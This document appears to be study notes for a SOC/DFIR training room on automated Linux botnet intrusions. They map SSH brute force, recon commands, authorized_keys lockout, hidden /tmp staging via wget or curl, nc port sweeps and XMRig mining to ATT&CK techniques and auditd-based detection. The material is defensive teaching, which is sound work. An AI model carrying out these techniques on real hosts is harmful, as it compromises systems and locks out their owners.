* `"Hack and Forget"` attacks are typically automated and executed at massive scale by botnets targeting exposed services and weak credentials.
* On Linux, almost every stage of an attack relies heavily on prebuilt system binaries and utilities such as `ls`, `cat`, `wget`, `curl`, `nohup`, `nc`, and `ssh` (`"living off the land"`).
* The most reliable way to detect and investigate malicious activity is combining `auditd` telemetry with process tree analysis (`pid` / `ppid` correlation) and authentication log review.

---

### Extra SOC / DFIR & Interview Summary (Full Room Wrap-Up)

#### 1. End-to-End Attack Lifecycle You Can Explain in an Assessment:

1. **Initial Access (`T1110` / `T1078`):** Automated botnets brute-force exposed SSH ports (`Accepted password` in `/var/log/auth.log`).
2. **Discovery (`T1082`, `T1033`, `T1057`, `T1518.001`):** Attackers run rapid recon commands (`whoami`, `id`, `last`, `uname -m`, `lscpu`, `/proc/cpuinfo`, `free -m`, `ps aux | egrep ...`) to profile hardware suitability and check for EDR/AV agents.
3. **Persistence / Lockout (`T1098.004`):** Attackers change account passwords and overwrite `~/.ssh/authorized_keys` to lock out rival botnets and legitimate administrators.
4. **Ingress Tool Transfer & Staging (`T1105`, `T1564.001`):** Payloads are fetched via `wget`, `curl`, or `scp` and unpacked into hidden directories under `/tmp` or `/var/tmp` (e.g., `/tmp/.X26-unix` or `/tmp/.apt`).
5. **Lateral Probing & Impact (`T1046`, `T1496`):** Internal SSH port sweeps (`nc` or custom scanners) look for nearby targets while a cryptominer (such as XMRig) launches in the background with `nohup` to exhaust CPU resources.

* **Oral Assessment Ready Answer:**
> *"In 'Hack and Forget' Linux intrusions, botnets gain SSH access and rely on native tools like `wget`, `curl`, `nc`, and `nohup` to profile the host, stage hidden payloads in `/tmp`, scan internal subnets on port 22, and run cryptominers. As a SOC analyst, I correlate SSH logins in `auth.log` with `auditd` `pid`/`ppid` process trees to separate legitimate admin work from automated post-exploitation chains."*
